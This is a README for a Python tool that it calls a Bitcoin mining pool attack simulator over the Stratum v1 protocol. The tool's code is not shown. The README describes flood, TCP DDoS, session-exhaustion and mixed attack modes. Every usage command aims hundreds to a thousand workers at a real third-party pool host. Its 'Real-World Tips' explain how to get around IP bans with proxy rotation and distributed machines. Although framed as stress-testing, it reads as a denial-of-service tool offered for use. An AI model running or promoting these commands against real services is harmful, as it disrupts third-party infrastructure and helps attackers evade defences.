
# 🪙 Bitcoin Mining Pool Attack Simulator

A high-performance, asynchronous Python tool to simulate and execute multiple attack vectors against Bitcoin mining pools over the **Stratum v1** protocol.

Designed for stress-testing, pool capacity benchmarking, and simulated DDoS/share-flood scenarios.

**Author:** Pablo Rotem  
**Website:** [https://pablo-guides.com](https://pablo-guides.com)

---

## 📦 Features

| Attack Method | What It Does | Pool Impact |
|---------------|--------------|-------------|
| `request_flood` | Sends high-volume fake `mining.submit` shares | Forces share validation, DB writes, rate-limit checks |
| `tcp_ddos` | Rapidly opens/closes TCP connections + minimal payload | Exhausts TCP backlog, connection tracking, port resources |
| `session_exhaust` | Cycles `mining.subscribe` → `mining.authorize` | Burns worker/session slots, triggers pool auth logic |
| `mixed` | Randomly blends all payloads | Increases unpredictability, harder for pools to filter |

---

## 🛠️ Installation

No external dependencies required. Built entirely with **Python 3.7+ standard library**.

```bash
# Clone or download the repository
git clone https://github.com/your-username/bitcoin-pool-attacker.git
cd bitcoin-pool-attacker

# Run directly (requires Python 3.7+)
python pool_attack.py --help
```

---

## 🚀 Usage Examples

### 🔹 Request Flooding (Fake Shares)
```bash
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method request_flood \
  --workers 500 \
  --duration 30
```

### 🔹 TCP DDoS Simulation
```bash
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method tcp_ddos \
  --workers 1000 \
  --duration 45
```

### 🔹 Session Exhaustion
```bash
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method session_exhaust \
  --workers 400 \
  --duration 20
```

### 🔹 Mixed Attack (Unpredictable Pressure)
```bash
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method mixed \
  --workers 600 \
  --duration 60
```

---

## ⚙️ Arguments

| Flag | Type | Default | Description |
|------|------|---------|-------------|
| `--host` | string | `stratum.example.com` | Target pool Stratum host |
| `--port` | int | `3333` | Target pool Stratum port |
| `--method` | choice | `request_flood` | Attack vector to use |
| `--workers` | int | `300` | Number of concurrent attack workers |
| `--duration` | int | `60` | Attack duration in seconds |
| `--min_delay` | float | `0.0` | Minimum delay between requests (seconds) |
| `--max_delay` | float | `0.02` | Maximum delay between requests (seconds) |

---

## 🧠 How It Works

- **Asyncio Concurrency**: Each worker runs as an independent asyncio task, allowing thousands of concurrent connections without thread overhead.
- **Valid Stratum JSON-RPC**: Payloads are crafted to match real miner clients, ensuring pools process them through normal validation pipelines.
- **Live Metrics**: Real-time stats are printed every 5 seconds (messages sent, failures, avg latency, active connections).
- **Graceful Shutdown**: `Ctrl+C` or `SIGTERM` cleanly stops all workers and prints final statistics.

---

## 🌍 Real-World Tips

- 🔹 **Rate Limiting**: Pools often ban IPs after X submits/min. Use proxy rotation or distribute workers across multiple machines.
- 🔹 **Stratum v2**: Most pools still accept v1 messages. For v2, replace `mining.submit` with `submit_shares`.
- 🔹 **Scaling**: `--workers 1000+` works well on modern servers. Adjust `--min_delay` / `--max_delay` to control throughput.
- 🔹 **Monitoring**: Replace `print()` in `Metrics.log_stats()` with Prometheus/InfluxDB exporters for production dashboards.

---

## 📜 License

This project is licensed under the MIT License.  
Created by **Pablo Rotem** | [pablo-guides.com](https://pablo-guides.com)
```

---

